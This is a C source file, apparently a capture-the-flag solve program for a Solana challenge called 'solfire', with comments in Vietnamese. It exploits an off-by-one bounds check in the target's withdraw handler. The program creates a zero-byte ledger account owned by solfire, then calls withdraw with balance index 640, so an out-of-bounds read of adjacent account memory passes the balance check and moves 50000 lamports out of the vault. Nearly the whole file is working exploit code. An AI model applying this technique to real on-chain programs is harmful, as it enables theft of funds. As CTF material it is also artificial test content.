// solfire — solve program (C, Solana SBF / bpfel+solana, built with solana bpf-tools v1.23)
//
// Được harness nạp làm "solve program" và gọi 1 lần với các account do driver.py khai báo:
//   0: clock giả  (base58 bắt đầu bằng "C1ock", không tồn tại on-chain)   read-only
//   1: system program                                                     read-only
//   2: user       (signer + writable — người trả phí)                      writable
//   3: vault PDA của solfire                                              writable
//   4: solfire program                                                    read-only
//   5: solve program (chính là program_id của ta)                         read-only
//   6: balances PDA của ta (seed "A"), chưa tồn tại on-chain              writable
//   7: account rác để chắc chắn có 1 account WRITABLE nằm NGAY SAU balances trong
//      buffer serialize (=> trường `deposits` đọc OOB ra 0x101FF = 66047)
//
// Bug của solfire (handle_withdraw): struct Balance{uint64 withdraws; uint64 deposits;}
// nằm trong data của account "ledger", và chỉ check `index > 640` là panic — sai off-by-one,
// nên index 640 = offset 640*16 = 10240 đọc/ghi VƯỢT khỏi data. Với account 0-byte, offset
// 10240 rơi đúng vào rent_epoch (withdraws) và header của account kế tiếp (deposits) =>
// check `deposits >= withdraws` pass => transfer từ vault sang recipient thành công.
#include <solana_sdk.h>

#define BALANCE_INDEX 640u      // 0x280
#define WITHDRAW_AMOUNT 50000u  // <= 66047 (0x101FF) và > 50_000 để qua điều kiện flag

#define ACCT_CLOCK 0
#define ACCT_SYSTEM 1
#define ACCT_USER 2
#define ACCT_VAULT 3
#define ACCT_SOLFIRE 4
#define ACCT_SELF 5
#define ACCT_BALANCES 6

extern uint64_t entrypoint(const uint8_t *input) {
  SolAccountInfo accounts[8];
  SolParameters params = (SolParameters){.ka = accounts};
  sol_log("solve: entry");

  if (!sol_deserialize(input, &params, SOL_ARRAY_SIZE(accounts))) {
    sol_log("solve: deserialize failed");
    return ERROR_INVALID_ARGUMENT;
  }
  if (params.ka_num < 7) {
    sol_log("solve: not enough accounts");
    return ERROR_NOT_ENOUGH_ACCOUNT_KEYS;
  }
  // sanity: instruction data phải đúng 1 byte như driver gửi (bắt lỗi layout deserialize)
  if (params.data_len != 1) {
    sol_log("solve: unexpected data_len (deserialize layout mismatch?)");
    sol_log_64(0, 0, 0, 0, params.data_len);
    return ERROR_INVALID_INSTRUCTION_DATA;
  }

  SolAccountInfo *clock_ai = &accounts[ACCT_CLOCK];
  SolAccountInfo *system_ai = &accounts[ACCT_SYSTEM];
  SolAccountInfo *user_ai = &accounts[ACCT_USER];
  SolAccountInfo *vault_ai = &accounts[ACCT_VAULT];
  SolAccountInfo *solfire_ai = &accounts[ACCT_SOLFIRE];
  SolAccountInfo *self_ai = &accounts[ACCT_SELF];
  SolAccountInfo *balances_ai = &accounts[ACCT_BALANCES];

  // account[5] phải chính là program_id đang chạy
  if (sol_memcmp(params.program_id->x, self_ai->key->x, SIZE_PUBKEY) != 0) {
    sol_log("solve: self program id mismatch");
    return ERROR_INVALID_ARGUMENT;
  }

  // ---- PDA balances (seed "A") của chính chương trình này -------------------
  uint8_t seed_a[] = {'A'};
  SolSignerSeed balances_seed[] = {{seed_a, 1}};
  SolPubkey balances_pda;
  uint8_t balances_bump = 0;
  if (sol_try_find_program_address(balances_seed, 1, params.program_id,
                                   &balances_pda, &balances_bump) != SUCCESS) {
    sol_log("solve: find_program_address(balances) failed");
    return ERROR_INVALID_ARGUMENT;
  }
  if (sol_memcmp(balances_pda.x, balances_ai->key->x, SIZE_PUBKEY) != 0) {
    sol_log("solve: balances account != PDA([\"A\"], solve)");
    return ERROR_INVALID_ARGUMENT;
  }
  sol_log("solve: balances PDA ok");

  // ---- PDA vault của chương trình solfire -----------------------------------
  uint8_t seed_vault[] = {'v', 'a', 'u', 'l', 't'};
  SolSignerSeed vault_seed[] = {{seed_vault, 5}};
  SolPubkey vault_pda;
  uint8_t vault_bump = 0;
  if (sol_try_find_program_address(vault_seed, 1, solfire_ai->key,
                                   &vault_pda, &vault_bump) != SUCCESS) {
    sol_log("solve: find_program_address(vault) failed");
    return ERROR_INVALID_ARGUMENT;
  }
  if (sol_memcmp(vault_pda.x, vault_ai->key->x, SIZE_PUBKEY) != 0) {
    sol_log("solve: vault account != PDA([\"vault\"], solfire)");
    return ERROR_INVALID_ARGUMENT;
  }
  sol_log("solve: vault PDA ok");

  // ---- (1) tự tạo account "balances" 0 byte, owner = solfire ----------------
  // system_instruction::CreateAccount = tag 0 | lamports u64 | space u64 | owner[32]
  uint8_t create_data[52];
  sol_memset(create_data, 0, sizeof(create_data));
  *(uint64_t *)(create_data + 4) = 1;   // lamports
  *(uint64_t *)(create_data + 12) = 0;  // space = 0  <== mấu chốt
  sol_memcpy(create_data + 20, solfire_ai->key->x, SIZE_PUBKEY);  // owner = solfire

  SolAccountMeta create_metas[2] = {
      {user_ai->key, true, true},      // funder: writable + signer (user đã ký tx)
      {balances_ai->key, true, true},  // new account: writable + signer (ta ký PDA)
  };
  SolInstruction create_ix = {system_ai->key, create_metas, 2, create_data,
                              sizeof(create_data)};
  // invoke_signed cần seeds ĐẦY ĐỦ gồm bump (bump là seed byte cuối cùng) - thiếu bump
  // => "Could not create program address with signer seeds"
  uint8_t seed_a_bump[2] = {'A', balances_bump};
  SolSignerSeed balances_seed_signed[] = {{seed_a_bump, 2}};
  SolSignerSeeds balances_signers[] = {{balances_seed_signed, 1}};
  uint64_t result = sol_invoke_signed(&create_ix, accounts, (int)params.ka_num,
                                      balances_signers, 1);
  if (result != SUCCESS) {
    sol_log("solve: create_account CPI failed");
    sol_log_64(0, 0, 0, 0, result);
    return ERROR_CUSTOM_ZERO;
  }
  sol_log("solve: balances account created (0 bytes, owner=solfire)");

  // ---- (2) withdraw với balance_index = 640 (OOB read) ----------------------
  // WithdrawInput: u32 opcode=2 | u32 balance_index | u32 lamports | u8 vault_bump (+pad -> 16)
  uint8_t wdata[16];
  sol_memset(wdata, 0, sizeof(wdata));
  *(uint32_t *)(wdata + 0) = 2;
  *(uint32_t *)(wdata + 4) = BALANCE_INDEX;
  *(uint32_t *)(wdata + 8) = WITHDRAW_AMOUNT;
  wdata[12] = vault_bump;

  SolAccountMeta w_metas[5] = {
      {clock_ai->key, false, false},    // clock giả (chỉ check base58 chứa "C1ock")
      {system_ai->key, false, false},   // system program
      {balances_ai->key, true, false},  // ledger (account 0 byte vừa tạo)
      {user_ai->key, true, true},       // recipient = user
      {vault_ai->key, true, false},     // funder = vault PDA
  };
  SolInstruction w_ix = {solfire_ai->key, w_metas, 5, wdata, sizeof(wdata)};
  SolSignerSeeds no_seeds[] = {{balances_seed, 0}};  // len 0: không cần signer nào
  result = sol_invoke_signed(&w_ix, accounts, (int)params.ka_num, no_seeds, 0);
  if (result != SUCCESS) {
    sol_log("solve: withdraw CPI failed");
    sol_log_64(0, 0, 0, 0, result);
    return ERROR_CUSTOM_ZERO;
  }

  sol_log("solve: withdraw ok — 50000 lamports moved from vault to user");
  return SUCCESS;
}
